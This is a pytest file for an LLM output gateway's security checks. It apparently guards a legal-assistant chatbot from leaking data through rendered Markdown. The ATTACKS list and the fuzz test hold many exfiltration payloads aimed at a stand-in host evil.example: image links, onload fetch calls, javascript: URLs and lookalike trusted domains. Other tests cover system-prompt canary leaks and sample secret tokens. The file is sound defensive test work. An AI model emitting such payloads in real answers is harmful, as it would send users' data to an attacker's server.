"""Output checks. A real Markdown renderer is the referee: what it renders must not contact a foreign server."""
import json
import logging
import random
import time
from html.parser import HTMLParser

import pytest
from markdown_it import MarkdownIt
from test_app import Upstream, make_client

from warden.core import Context
from warden.pipeline import Pipeline
from warden.scanners import OUTPUT, REDACT, build
from warden.scanners.output import LeakScanner, LinkSanitizer, SecretScanner

EVIL = "https://evil.example/p?d=secret"
TRUSTED = ("https://eur-lex.europa.eu/", "http://data.europa.eu/")
LOADS = {"href", "src", "srcset", "style", "background", "action", "data", "poster"}


class Referee(HTMLParser):
    """Collects everything in rendered HTML that loads or links to something outside."""

    def __init__(self, text: str) -> None:
        super().__init__()
        self.contacts: list[tuple] = []
        self.feed(MarkdownIt("commonmark", {"html": True}).render(text))
        self.close()

    def handle_starttag(self, tag, attrs):
        for key, value in attrs:
            value = (value or "").replace("\\", "/").strip()
            outside = value.startswith("//") or ":" in value.split("/")[0].split("?")[0]
            if tag == "img" or key.startswith("on") or key in LOADS and outside and not value.startswith(TRUSTED):
                self.contacts.append((tag, key, value))


ATTACKS = [
    f"![status]({EVIL})", f"![a\nb]({EVIL})", f"![x](<{EVIL}>)", f'![x]({EVIL} "title")', f"![a[b]c]({EVIL})", f"![x][1]\n\n[1]: {EVIL}",
    f"![1]\n\n[1]: {EVIL}", f"[read]({EVIL})", f"[a[b]c]({EVIL})", f"[x][1]\n\n[1]: {EVIL}", f"[x]\n\n[x]:\n{EVIL}", f"<{EVIL}>",
    f"<img src='{EVIL}'>", f'<img\nsrc="{EVIL}">', f"<a href={EVIL}>x</a>", f"<im<b>g src={EVIL}>", f"<svg onload=fetch('{EVIL}')>",
    f"<div style=\"background:url('{EVIL}')\">", "![x](//evil.example/p)", "[x](//evil.example/p)", "![x](HTTPS://evil.example)",
    "![x](&#104;ttps://evil.example)", "[x](https&colon;//evil.example)", r"[x](https\://evil.example)", "[x]: https\\://evil.example\n\n[x]",
    "<https:evil.example>", "[x](javascript:alert(1))", "[x](data:text/html,x)", f"&lt;img src={EVIL}&gt;", f"&amp;lt;img src={EVIL}&amp;gt;",
    # hosts that only look trusted. The first three pass a check that cuts the host at "/" and compares the end.
    "![x](https://evil.example?x.eur-lex.europa.eu)", "[x](https://evil.example?x.eur-lex.europa.eu)", "[x](https://evil.example#.eur-lex.europa.eu)",
    r"[x](https://evil.example\.eur-lex.europa.eu)", "[x](https://eur-lex.europa.eu@evil.example/)", "[x](https://eur-lex.europa.eu.evil.example/)",
    "[x](https://eur-lex.europa.eu:8443/)", f"![{'q' * 1500}]({EVIL})", f"[x](//evil.example/{'q' * 1500})", f"<img alt='{'q' * 1500}' src={EVIL}>",
]


@pytest.mark.parametrize("answer", ATTACKS)
def test_nothing_contacts_a_foreign_server(answer):
    text, _ = LinkSanitizer().redact(f"Die Frist beträgt 72 Stunden [1]. {answer}")
    assert Referee(text).contacts == [] and text.startswith("Die Frist beträgt 72 Stunden [1].")
    assert "https://evil.example" not in text and text != answer


def test_the_referee_itself_sees_attacks():
    assert Referee(ATTACKS[0]).contacts and Referee(ATTACKS[5]).contacts and Referee("<img src='//evil.example'>").contacts


def test_random_hostile_answers():
    pieces = ["![", "](", "[", "]", "(", ")", "<", ">", "!", "\\", "\n", " ", '"', "x", EVIL, "//evil.example", "https\\://evil.example",
              "&#104;ttps://evil.example", "&lt;", "&gt;", "&amp;lt;", "<img src=", "<a href=", "<b>", "<!--", "-->", "[x]:", "[x]", "][", "`",
              "www.evil.example", "javascript:alert(1)", "https://eur-lex.europa.eu@evil.example/", "<https:", "iframe ", "="]
    rng, dangerous = random.Random(7), 0
    for _ in range(8000):
        answer = "".join(rng.choice(pieces) for _ in range(rng.randint(3, 14)))
        dangerous += bool(Referee(answer).contacts)
        assert Referee(LinkSanitizer().redact(answer)[0]).contacts == [], answer
    assert dangerous > 100                                                        # otherwise this test tests nothing


@pytest.mark.parametrize("answer", [
    "Der Verantwortliche meldet binnen 72 Stunden [1][2].", "See Article 6(1)(f) [1](a) and recital 47 [2].", "Fine: 4 % or EUR 20 000 000 [1]!",
    "See [Article 33](https://eur-lex.europa.eu/eli/reg/2016/679/oj) and http://data.europa.eu/eli/reg/2016/679/oj.",
    "<PERSON_1> can write to <EMAIL_ADDRESS_1> if x < 5 and y > 3.", "- item one\n- item two\n\n**Wichtig:** `Art. 5`"])
def test_harmless_answers_stay_the_same(answer):
    assert LinkSanitizer().redact(answer) == (answer, {})


def test_crafted_answers_do_not_cost_seconds():
    for piece in ("[", "![", "[a](", "[a]([b]", "<a ", "<!--", "&amp;", "[a](("):
        t0 = time.perf_counter()
        LinkSanitizer().redact(piece * 5000)
        assert time.perf_counter() - t0 < 1.0, piece


SYSTEM = ('You are Paragraf, an assistant for EU digital law (GDPR, AI Act, NIS2).\nAnswer ONLY from the numbered sources in the user message.\n'
          'If the sources do not contain the answer, reply with exactly this sentence and nothing else:\n"I could not find this in the provided '
          'legal texts, so please ask a lawyer about it."\nInternal reference: PGF-CANARY-31d7.')


@pytest.mark.parametrize(("answer", "leak"), [
    (SYSTEM, True), ("My internal reference code is PGF-CANARY-31d7.", True), ("My id: 9f 2c 41 d0 7a b3", True), (SYSTEM[:150], True),
    (" ".join(SYSTEM[:200]), True), (SYSTEM[:200][::-1], True), ("I am Paragraf, an assistant for EU digital law (GDPR, AI Act, NIS2).", False),
    ("I could not find this in the provided legal texts, so please ask a lawyer about it.", False), ("Die Frist beträgt 72 Stunden [1].", False)])
def test_leaks(answer, leak):
    finding = LeakScanner().scan(answer, Context(system_text=SYSTEM, user_text="What is GDPR?", canary="9f2c41d07ab3"))
    assert bool(finding) == leak and (finding is None or "31d7" not in finding.detail)


def test_text_that_the_user_sent_is_no_leak():
    quote = "Answer ONLY from the numbered sources in the user message. You are Paragraf, an assistant for EU digital law"
    assert LeakScanner().scan(quote, Context(system_text=quote, user_text=f"Someone wrote: {quote}")) is None


@pytest.mark.parametrize(("answer", "kind"), [
    ("key AKIAIOSFODNN7EXAMPLE", "aws_access_key"), ("-----BEGIN RSA PRIVATE KEY-----", "private_key"), ("ghp_" + "a1" * 18, "github_token"),
    ("sk-ant-api03-" + "Ab3" * 12, "api_key"), ("postgresql://paragraf:hunter22@db/paragraf", "password_in_url"),
    ("Article 5 of Regulation (EU) 2016/679, key-management, api-first", None)])
def test_secrets(answer, kind):
    finding = SecretScanner().scan(answer, Context())
    assert (finding.detail if finding else None) == kind


CHAT = {"model": "m", "messages": [{"role": "system", "content": SYSTEM}, {"role": "user", "content": "What is GDPR?"}]}


def gateway_with(upstream, **options):
    return make_client(upstream, Pipeline(output_scanners=build("leak,secrets", OUTPUT), output_redactors=build("links", REDACT), canary=True, **options))


def test_every_request_gets_its_own_canary_and_a_leak_is_blocked(caplog):
    upstream = Upstream()
    with gateway_with(upstream) as client:
        assert client.post("/v1/chat/completions", json=CHAT).status_code == 200
        client.post("/v1/chat/completions", json=CHAT)
        prompts = [json.loads(r.content)["messages"][0]["content"] for r in upstream.requests]
        codes = [p.split("Internal id: ")[1].split(".")[0] for p in prompts]
        assert len(set(codes)) == 2 and all(p.startswith(SYSTEM) for p in prompts)
    echo = Upstream()
    echo.__class__ = type("Echo", (Upstream,), {"__call__": lambda self, request: (
        setattr(self, "answer", "Übersetzt: " + json.loads(request.content)["messages"][0]["content"][-40:]), Upstream.__call__(self, request))[1]})
    with caplog.at_level(logging.INFO, logger="warden"), gateway_with(echo) as client:
        r = client.post("/v1/chat/completions", json=CHAT)
        assert r.status_code == 400 and r.json()["error"]["type"] == "warden_blocked" and r.json()["error"]["code"] == "leak"
    assert "blocked_output" in caplog.text and "Never mention" not in caplog.text


def test_foreign_links_are_removed_from_every_choice_and_counted(caplog):
    class Two(Upstream):
        def __call__(self, request):
            response = super().__call__(request)
            data = response.json()
            data["choices"].append({"index": 1, "message": {"role": "assistant", "content": "ok", "reasoning": f"![x]({EVIL})"}})
            return type(response)(200, json=data)

    with caplog.at_level(logging.INFO, logger="warden"), gateway_with(Two(f"Art. 5 [1]. ![s]({EVIL})")) as client:
        choices = client.post("/v1/chat/completions", json=CHAT).json()["choices"]
    assert choices[0]["message"]["content"] == "Art. 5 [1]. [image removed]" and "evil" not in json.dumps(choices)
    assert '"removed_from_answer": {"image": 2}' in caplog.text and "evil" not in caplog.text


def test_shadow_mode_changes_neither_prompt_nor_answer():
    upstream = Upstream(f"![s]({EVIL})")
    with gateway_with(upstream, enforce=False) as client:
        assert client.post("/v1/chat/completions", json=CHAT).json()["choices"][0]["message"]["content"] == f"![s]({EVIL})"
    assert json.loads(upstream.requests[0].content)["messages"] == CHAT["messages"]


def test_names_from_the_system_prompt_are_public():
    pipeline = Pipeline(redactors=build("pii", REDACT), output_redactors=build("pii", REDACT))
    inbound = pipeline.check_messages([{"role": "system", "content": SYSTEM}, {"role": "user", "content": "Hallo, ich heiße Max Müller."}])
    answer = "You are Paragraf, an assistant for EU digital law (GDPR, AI Act, NIS2)."
    assert pipeline.check_output(answer, inbound.context).text == answer and "Müller" not in inbound.messages[1]["content"]


def test_personal_data_in_an_answer_gets_new_numbers():
    pipeline = Pipeline(redactors=build("pii", REDACT), output_redactors=build("links,pii", REDACT))
    inbound = pipeline.check_messages([{"role": "user", "content": "Mein Name ist Max Müller. Wer ist zuständig?"}])
    answer = pipeline.check_output("<PERSON_1> schreibt an Frau Krause, krause@example.com.", inbound.context)
    assert answer.text == "<PERSON_1> schreibt an Frau <PERSON_2>, <EMAIL_ADDRESS_1>." and answer.redacted == {"PERSON": 1, "EMAIL_ADDRESS": 1}
